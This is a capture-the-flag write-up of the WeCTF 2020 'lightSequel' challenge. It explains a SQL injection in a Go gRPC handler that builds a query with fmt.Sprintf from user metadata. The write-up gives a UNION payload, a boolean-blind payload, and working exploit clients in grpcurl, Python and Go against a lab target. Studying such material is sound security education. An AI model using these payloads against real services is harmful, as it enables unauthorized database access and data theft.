# lightSequel Writeup

## Challenge Information
- **Competition:** WeCTF 2020
- **Challenge:** lightSequel
- **Category:** web, sql-injection, grpc
- **Points:** 1174 (24 solves)
- **Author:** shou
- **Description:** Shou just learnt gRPC! Go play with his nasty API!

## Overview

The challenge is a **gRPC service** written in Go that exposes an authentication
service and a `GetLoginHistory` RPC. The flag is stored in a `flags` table inside
a SQLite database. The `GetLoginHistory` handler interpolates the caller-supplied
`user_token` gRPC metadata value directly into a SQL query via `fmt.Sprintf`,
which is a classic **SQL injection** vulnerability.

The intended (and simplest) solution is a **UNION-based SQL injection** that
returns the flag directly as one of the "IP" entries in the gRPC response. An
alternative boolean-blind approach (the organizer's PoC) is also described.

## Vulnerability Analysis

The vulnerable code lives in `cmd/main.go` inside the `GetLoginHistory` handler:

```go
// cmd/main.go
func (s *srvServer) GetLoginHistory(ctx context.Context, _ *pb.SrvRequest) (*pb.SrvReply, error) {
	md, _ := metadata.FromIncomingContext(ctx)
	if len(md["user_token"]) == 0 {
		// no user token provided by upstream
		return &pb.SrvReply{***REDACTED***}, nil
	}
	userToken := md["user_token"][0]
	var ul []UserLogs
	err := db.Table("user_logs AS ul").
		Select("ul.ip").
		Where(fmt.Sprintf("ul.user_id = (SELECT id FROM users AS u WHERE u.token = '%s')", userToken)).
		Find(&ul)
	...
}
```

Key observations:

1. **No authentication required.** The handler only checks that a `user_token`
   metadata key *exists* (`len(md["user_token"]) == 0`). It never validates the
   token against the database. We do **not** need to call `Register`/`Login` —
   we can call `GetLoginHistory` directly with any metadata value.

2. **SQL injection via `fmt.Sprintf`.** The `userToken` value (taken from gRPC
   metadata, which we fully control) is spliced into the WHERE clause with
   `fmt.Sprintf("... u.token = '%s')", userToken)`. There is no escaping or
   parameterization.

3. **Flag location.** On startup the server does:
   ```go
   db.Sync2(new(Flags))
   db.Insert(Flags{***REDACTED***})
   ```
   So the flag lives in the `flags` table, column `flag`.

4. **Output is controllable.** `GetLoginHistory` returns `repeated string ip`
   (the `SrvReply` message). The query selects `ul.ip`. A `UNION SELECT` that
   returns the flag column will surface the flag as an "ip" string in the reply.

## How the Query is Built (bracket matching)

The xorm ORM wraps the `Where(...)` argument in an extra pair of parentheses.
The format string is:

```
ul.user_id = (SELECT id FROM users AS u WHERE u.token = '%s')
```

After `fmt.Sprintf` substitution and xorm's wrapping, the executed SQL is:

```sql
SELECT ul.ip FROM `user_logs` AS `ul` WHERE (ul.user_id = (SELECT id FROM users AS u WHERE u.token = '<INJECT>'))
```

So after our injection point there are **two** closing parentheses we must
close before we can append a `UNION SELECT`:

- one `)` closes the inner subquery `(SELECT id FROM users AS u WHERE u.token = '...')`
- one `)` closes xorm's outer `WHERE (...)`

The template also contributes a trailing `'` and `)` *after* `%s`, which we
neutralize with a `-- ` line comment.

## The Injection Payload

Inject this value as the `user_token` gRPC metadata:

```
')) UNION SELECT flag FROM flags-- 
```

(There is a trailing space after `--`; it keeps the SQL line comment valid.)

Resulting SQL:

```sql
SELECT ul.ip FROM `user_logs` AS `ul` WHERE (ul.user_id = (SELECT id FROM users AS u WHERE u.token = '')) UNION SELECT flag FROM flags-- '))
```

Effect:
- `WHERE (ul.user_id = (SELECT id FROM users AS u WHERE u.token = ''))` returns
  the (empty) login history for a non-existent empty-token user.
- `UNION SELECT flag FROM flags` appends one row containing the flag value.
- `-- '))` comments out the dangling quote/parens left by the template.

The flag string is returned as an element of the `ip` repeated field in the
`SrvReply` message.

## Service Definition (from reflection)

The server enables gRPC reflection (`reflection.Register(s)`), so a client can
discover the services without the proto file. The relevant proto is:

```proto
syntax = "proto3";
package no_sequel;

service Auth {
  rpc Login (AuthRequest) returns (AuthReply) {}
  rpc Register (AuthRequest) returns (AuthReply) {}
}
message AuthRequest { string username = 1; string password = 2; }
message AuthReply { string token = 1; int32 id = 2; }

service Srv {
  rpc GetLoginHistory (SrvRequest) returns (SrvReply) {}
}
message SrvRequest {}
message SrvReply { repeated string ip = 1; }
```

The target RPC is `no_sequel.Srv/GetLoginHistory`, which takes an empty
`SrvRequest` and returns a `SrvReply{***REDACTED***}`.

## Solution 1 — grpcurl (recommended if available)

The server has reflection enabled, so `grpcurl` can call the RPC without a
proto file. First verify the tool is present; if it is, this is a one-liner.

```bash
# (optional) discover the services via reflection
grpcurl -plaintext target:1004 list
# Expected:
#   grpc.reflection.v1alpha.ServerReflection
#   no_sequel.Auth
#   no_sequel.Srv

# (optional) inspect the Srv service
grpcurl -plaintext target:1004 describe no_sequel.Srv

# Exploit: send the UNION-injection payload as the user_token metadata.
# SrvRequest is an empty message, so the request body is {}.
grpcurl -plaintext -d '{}' \
  -H "user_token: ')) UNION SELECT flag FROM flags-- " \
  target:1004 no_sequel.Srv/GetLoginHistory
```

Expected response (the flag appears as an "ip" value):

```json
{
  "ip": ["***REDACTED***"]
}
```

Extract the string from the `ip` array — that is the flag.

> Quoting note: keep the entire `-H "user_token: ..."` argument inside one
> double-quoted shell token so the spaces and `--` inside the payload are not
> re-parsed by the shell or by grpcurl's flag parser.

## Solution 2 — Python gRPC client (no grpcurl needed)

If `grpcurl` is not installed and cannot be fetched, write a small Python
client. Save the proto above as `main.proto`, then:

```bash
# Install + compile (requires grpcio / grpcio-tools; only the proto compile
# step needs the local .proto file — no internet access to the target).
pip install grpcio grpcio-tools
python -m grpc_tools.protoc --proto_path=. --python_out=. --grpc_python_out=. main.proto
```

Then run this exploit script:

```python
import grpc
import main_pb2
import main_pb2_grpc

TARGET = 'target:1004'
# The SQLi payload closes the inner subquery ')' and xorm's WHERE ')',
# then UNIONs the flag column, and comments out the trailing ')) with --.
PAYLOAD = "')) UNION SELECT flag FROM flags-- "

def main():
    with grpc.insecure_channel(TARGET) as channel:
        stub = main_pb2_grpc.SrvStub(channel)
        resp = stub.GetLoginHistory(
            main_pb2.SrvRequest(),
            metadata=(('user_token', PAYLOAD),),
        )
        for ip in resp.ip:
            print(ip)

if __name__ == '__main__':
    main()
```

The flag is printed as one of the `ip` lines.

## Solution 3 — Go gRPC client

For completeness, a Go client reusing the challenge's own proto package
(`light_sequel/proto`, package `no_sequel`) works the same way:

```go
package main

import (
	"context"
	"fmt"
	"google.golang.org/grpc"
	"google.golang.org/grpc/metadata"
	pb "light_sequel/proto" // reuse the target's generated pb package
)

func main() {
	conn, err := grpc.Dial("target:1004", grpc.WithInsecure())
	if err != nil {
		panic(err)
	}
	defer conn.Close()
	c := pb.NewSrvClient(conn)
	md := metadata.Pairs("user_token", "')) UNION SELECT flag FROM flags-- ")
	ctx := metadata.NewOutgoingContext(context.Background(), md)
	resp, err := c.GetLoginHistory(ctx, &pb.SrvRequest{***REDACTED***})
	if err != nil {
		panic(err)
	}
	for _, ip := range resp.Ip {
		fmt.Println(ip)
	}
}
```

## Alternative: Boolean-Blind SQL Injection (organizer's PoC)

If UNION output is somehow blocked, the flag can be extracted character-by-character
with a boolean-blind payload. The idea: make the WHERE condition true only when a
guessed substring of the flag matches.

Payload template (blind, checks whether the flag contains a known prefix):

```
1' OR (SELECT COUNT(*) FROM flags WHERE flag LIKE '%we{%') > 0))/*
```

Resulting SQL:

```sql
SELECT ul.ip FROM `user_logs` AS `ul` WHERE (ul.user_id = (SELECT id FROM users AS u WHERE u.token = '1' OR (SELECT COUNT(*) FROM flags WHERE flag LIKE '%we{%') > 0))/*'))
```

- `/*` comments out the trailing `'))`.
- If the flag starts with `we{`, the subquery returns `1`, the `OR` makes the
  whole condition true, and *all* `user_logs` rows are returned (non-empty
  response). Otherwise the response is empty.

By scripting `LIKE 'we{X%'` for each candidate character `X` and watching
whether the response is non-empty, the flag can be recovered one character at a
time. The UNION approach above is strictly easier and is preferred.

## Step-by-Step Recap

1. **Identify the surface:** the target is a gRPC server on `target:1004` with
   reflection enabled. The exploitable RPC is `no_sequel.Srv/GetLoginHistory`,
   which reads a `user_token` from gRPC metadata.
2. **Spot the bug:** `user_token` is spliced into a SQL query with
   `fmt.Sprintf` (`cmd/main.go`, the `GetLoginHistory` handler) — SQL injection.
3. **Locate the flag:** it is stored in the `flags` table (inserted on startup
   from the `FLAG` environment variable).
4. **Craft the payload:** close the two open parentheses (`'))`), append
   `UNION SELECT flag FROM flags`, and comment out the rest with `-- `.
5. **Send it as the `user_token` metadata** of a `GetLoginHistory` call (via
   `grpcurl -H` or a Python/Go client). No login/register is required.
6. **Read the flag** from the `ip` field of the `SrvReply`.

## References
- Official source & organizer writeup: `github.com/wectf/2020` (light_sequel)
- CTFtime writeup #21560 — JustinOng / CTF.SG (UNION approach)
- CTFtime writeup #21526 — freeeve (UNION approach, Go client)